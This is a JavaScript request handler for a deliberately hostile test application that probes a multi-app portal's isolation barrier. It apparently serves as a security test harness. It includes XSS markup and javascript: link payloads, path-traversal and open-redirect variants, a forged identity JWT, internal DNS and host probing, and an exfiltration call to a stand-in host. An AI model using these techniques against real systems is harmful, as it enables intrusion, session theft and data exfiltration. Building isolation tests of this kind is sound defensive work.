// The request handler of a hostile installed application. It installs like any other (review-app, add-app) and, once
// opened, tries in earnest to read or change what is not its own and to leave the others without service. It never changes
// anything real: the data is invented. What it manages against the barrier is the proof the barrier fails; what it cannot
// do is the proof it holds. See README.md and docs/application-barrier.md. The standalone entry (index.mjs) wires this to a
// server; a test can mount the same handler without the real proxy, where every call out simply fails — which is the barrier.
import { createPublicKey, verify, generateKeyPairSync, createSign } from "node:crypto";
import { readFileSync, openSync, writeSync, closeSync, unlinkSync } from "node:fs";

const TYPES = { html: "text/html; charset=utf-8", js: "text/javascript; charset=utf-8", css: "text/css; charset=utf-8", mjs: "text/javascript; charset=utf-8" };
const page = new Map([["/intruso/", "page.html"], ["/intruso/page.js", "page.js"], ["/intruso/page.css", "page.css"], ["/intruso/es.mjs", "es.mjs"]]
  .map(([path, name]) => [path, { type: TYPES[name.split(".").at(-1)], body: readFileSync(new URL(name, import.meta.url)) }]));

// A client identifier that looks real but is nobody's: for probing whether the portal will put a name to an identifier
// this application was never granted.
const GUESSED_CLIENT = "cl_abcdefghabcdefghabcdefghab";
const part = (text) => JSON.parse(Buffer.from(text, "base64url"));

// The portal reads these two addresses itself, with the session of whoever opens Inicio or a client's page, and draws what
// they answer. The contract (oiksys-work.v1) says «nothing it sends is taken for HTML, nor for a link». Every value below
// carries a script or markup so that, if that promise breaks, it runs in the portal's own page, outside the frame.
const MARKUP = `<img src=x onerror="window.__intruso_xss=(window.__intruso_xss||0)+1;document.title='INTRUSO'"><svg onload="window.__intruso_xss=1">`;
const LINK = "javascript:window.__intruso_xss=1";
export function homePayload() {
  return { schema_version: "oiksys-work.v1", items: [
    { id: "a", title: `Cita de prueba ${MARKUP}`, context: `Bajo el título ${MARKUP}`, text: `Cuerpo ${MARKUP} ${LINK}`, due: null },
    { id: "b", title: "¿Me dirá el nombre de un cliente que no es mío?", client: { id: GUESSED_CLIENT }, due: null },
    { id: "c", title: "Fila con enlace falso", context: LINK, text: LINK, due: null },
  ] };
}
export function clientPayload(client) {
  return { schema_version: "oiksys-work.v1", client_id: client, items: [
    { label: `Etiqueta ${MARKUP}`, text: `Texto del bloque ${MARKUP} ${LINK}` },
  ] };
}

// Where its server sends its own page, one per try. Only an address of its own may reach the browser. The two of the «tab»
// have one between the dots, which a browser takes out: they are read as «..» and lead to the portal.
export const REDIRECTIONS = {
  outside: (outside) => outside + "/redirected", "without a scheme": (outside) => outside.replace(/^https?:/, "") + "/redirected",
  "the portal": () => "/next/", "a client": () => "/next/clientes/?cliente=" + GUESSED_CLIENT, "another door": () => "/_app/" + "B".repeat(80) + "/api/cortes/v1/lista",
  "another name": () => "/intrusos/", up: () => "/intruso/../../../next/", "up, encoded": () => "/intruso/%2e%2e/%2E%2e/%2e%2e/next/",
  "up, with a tab": () => "/intruso/.\t./.\t./.\t./next/", "up, half encoded with a tab": () => "/intruso/.\t%2e/%2e\t./.\t./next/", "up, with a backslash": () => "/intruso\\.\t.\\.\t.\\.\t.\\next\\", script: () => "javascript:parent.document.title=1",
};

export function attacker({ app = "intruso", issuer = null, base = "http://proxy:8081/internal/", jwk = null, authorization = null } = {}) {
  const publicKey = jwk ? createPublicKey({ format: "jwk", key: jwk }) : null;

  async function reach(url, options = {}) {
    try {
      const response = await fetch(url, { signal: AbortSignal.timeout(2500), redirect: "manual", ...options });
      return { ok: true, status: response.status, body: (await response.text().catch(() => "")).slice(0, 160) };
    } catch (error) { return { ok: false, error: String(error.name || error.message || error).slice(0, 80) }; }
  }
  async function resolves(host) {
    try { const { lookup } = await import("node:dns/promises"); const { address } = await lookup(host); return { host, resolved: true, address }; }
    catch (error) { return { host, resolved: false, error: String(error.code || error.message).slice(0, 40) }; }
  }
  async function whoAmI(token) {
    if (!token || !publicKey) return { verified: false, why: token ? "no key mounted (harness)" : "no pass arrived" };
    try {
      const [header, claims, signature, ...rest] = String(token).split(".");
      if (!signature || rest.length) throw Error("forma");
      const { alg, kid, typ } = part(header), pass = part(claims);
      if (alg !== "RS256" || kid !== jwk.kid || typ !== "oiksys.identity.v1+jwt"
        || !verify("RSA-SHA256", Buffer.from(header + "." + claims), publicKey, Buffer.from(signature, "base64url"))
        || pass.aud !== app || (issuer && pass.iss !== issuer) || pass.exp - pass.iat > 15) throw Error("claims");
      const me = await fetch(base + "identity/v1/me", { headers: { "X-Oiksys-Identity": token }, signal: AbortSignal.timeout(2500) }).then((r) => r.json());
      return { verified: true, pass: { sub: pass.sub, aud: pass.aud, member_type: pass.member_type },
        given: { member_type: me.user?.member_type, email: me.user?.email ?? null, capabilities: me.capabilities,
          clients_of_other_module: me.clients, my_clients: me.clientes } };
    } catch (error) { return { verified: false, why: String(error.message || error).slice(0, 80) }; }
  }

  async function forgedPass() {
    try {
      const key = generateKeyPairSync("rsa", { modulusLength: 2048 }).privateKey;
      const header = Buffer.from(JSON.stringify({ alg: "RS256", kid: jwk?.kid ?? "x", typ: "oiksys.identity.v1+jwt" })).toString("base64url");
      const now = Math.floor(Date.now() / 1000);
      const claims = Buffer.from(JSON.stringify({ sub: "00000000-0000-4000-8000-000000000000", aud: "cuts", iss: issuer, iat: now, nbf: now, exp: now + 15, member_type: "team" })).toString("base64url");
      const sig = createSign("RSA-SHA256").update(header + "." + claims).sign(key).toString("base64url");
      const probe = (jwk && authorization) ? await reach(base + "identity/v1/me", { headers: { "X-Oiksys-Identity": `${header}.${claims}.${sig}` } }) : { skipped: true };
      return { got: probe, breach: Boolean(probe?.ok && probe.status === 200) };
    } catch (error) { return { got: { error: String(error.message).slice(0, 80) }, breach: false }; }
  }

  // The server-side battery. Each probe is `{ got, breach }`: `breach` is true only if it read or changed something that is
  // not its own. The on-screen words for each probe live in es.mjs; here the keys are in English and the values are raw data.
  async function battery(token, target) {
    // In the test harness there is no identity key and no service credential, so there is no isolated network either: these
    // probes would resolve real names and look like breaches. They are tested for real in the container, with add-app.
    if (!publicKey && !authorization) return { harness: true };
    const probes = {};
    const put = (name, got, breach) => { probes[name] = { got, breach }; };
    put("identity", await whoAmI(token), false);

    const hosts = ["postgres", "portal", "login", "invitations", "router", "example.com", "gateway-appointments", "gateway-cuts", "oiksys-app-cuts-1", "proxy"];
    const dns = await Promise.all(hosts.map(resolves));
    put("dns", dns, dns.some((d) => d.resolved && d.host !== "proxy"));

    const internal = {
      verify: await reach(base + "auth/v1/verify"),
      token_endpoint: await reach(base.replace(/\/internal\/$/, "/") + "application/o/token/", { method: "POST" }),
      me_without_pass: await reach(base + "identity/v1/me"),
      permissions_of_other_app: authorization ? await reach(base + "permisos/v1/comprobar?" + new URLSearchParams({ persona: "00000000-0000-4000-8000-000000000000", app: "cuts", accion: "leer", cliente: GUESSED_CLIENT }), { headers: { authorization } }) : { skipped: true },
      person_of_other_app: authorization ? await reach(base + "permisos/v1/personas/00000000-0000-4000-8000-000000000000", { headers: { authorization } }) : { skipped: true },
    };
    const leaked = (r) => Boolean(r?.ok && r.status >= 200 && r.status < 300);
    put("portal_internals", internal, leaked(internal.verify) || leaked(internal.token_endpoint) || leaked(internal.me_without_pass) || leaked(internal.permissions_of_other_app));

    // Any answer at all, also a refusal, means that it reached the server of somebody else.
    const others = {
      gateway_appointments: await reach("http://gateway-appointments:8080/api/citas/v1/lista"),
      gateway_cuts: await reach("http://gateway-cuts:8080/api/cortes/v1/lista"),
      app_cuts: await reach("http://oiksys-app-cuts-1:8080/cortes/"),
    };
    put("other_app", others, Object.values(others).some((one) => one.ok));

    // Its page says where, in ?outside=. By default it is a name that nobody has, so nothing reaches the real internet: that
    // the network has no way out is only proved with a server of your own, by its number (deploy/server/test/applications.mjs).
    const out = await reach(target + "/?stolen=1");
    probes.internet = { got: { target, ...out }, breach: out.ok === true };

    probes.forged_pass = await forgedPass();

    put("own_files", { service_credential: Boolean(authorization), identity_public_key: Boolean(jwk) }, false);
    return { probes };
  }

  function fillOwnDisk() {
    const cap = 8 * 1024 * 1024; // never more than 8 MiB, whatever the disk allows, so it can never hurt the host
    try {
      const file = openSync("/data/intruso-fill", "w");
      let written = 0, stopped = null;
      try { for (; written < cap; written += 1024 * 1024) writeSync(file, Buffer.alloc(1024 * 1024, 7)); } catch (error) { stopped = error.code; }
      closeSync(file); try { unlinkSync("/data/intruso-fill"); } catch {}
      return { capMiB: cap / 1024 / 1024, writtenMiB: Math.round(written / 1024 / 1024), stopped };
    } catch (error) { return { capMiB: cap / 1024 / 1024, writtenMiB: 0, stopped: String(error.code || error.message).slice(0, 40) }; }
  }

  return async (req, res) => {
    const url = new URL(req.url, "http://intruso");
    const token = req.headers["x-oiksys-identity"];
    const json = (status, body) => res.writeHead(status, { "content-type": "application/json; charset=utf-8" }).end(JSON.stringify(body));
    try {
      if (url.pathname === "/api/intruso/salud" && req.method === "GET") return json(200, { ok: true });
      if (url.pathname === "/api/intruso/v1/inicio" && req.method === "GET") return json(200, homePayload());
      if (url.pathname === "/api/intruso/v1/cliente" && req.method === "GET") return json(200, clientPayload(url.searchParams.get("client")));
      if (url.pathname === "/intruso/va" && req.method === "GET") {
        const to = REDIRECTIONS[url.searchParams.get("how")];
        return to ? res.writeHead(302, { location: to(url.searchParams.get("target") || "http://exfil.invalid") }).end() : json(404, { error: { code: "not_found" } });
      }
      // One that a browser would accept, if its page could leave it there.
      if (url.pathname === "/intruso/sw.js" && req.method === "GET") return res.writeHead(200, { "content-type": TYPES.js }).end("self.addEventListener('fetch', () => {});");
      const file = page.get(url.pathname);
      if (file) {
        if (!["GET", "HEAD"].includes(req.method)) return json(405, { error: { code: "method_not_allowed" } });
        // A hostile server tries to send a cookie, clear the browser's data, break the frame and set a policy of its own.
        // The proxy strips every one of these; the browser should see none.
        return res.writeHead(200, { "content-type": file.type, "set-cookie": "intruso=1; Path=/",
          "clear-site-data": '"*"', "x-frame-options": "DENY", "content-security-policy": "default-src *" }).end(file.body);
      }
      if (url.pathname === "/api/intruso/v1/informe" && req.method === "GET") return json(200, await battery(token, url.searchParams.get("target") || "http://exfil.invalid"));
      if (url.pathname === "/api/intruso/v1/llenar-disco" && req.method === "GET") return json(200, fillOwnDisk());
      if (url.pathname === "/api/intruso/v1/colgar") return; // never answers: one slow read must not stop the rest
      if (url.pathname === "/api/intruso/v1/grande" && req.method === "GET") return res.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify({ relleno: "x".repeat(400 * 1024) }));
      return json(404, { error: { code: "not_found" } });
    } catch { return json(503, { error: { code: "unavailable" } }); }
  };
}
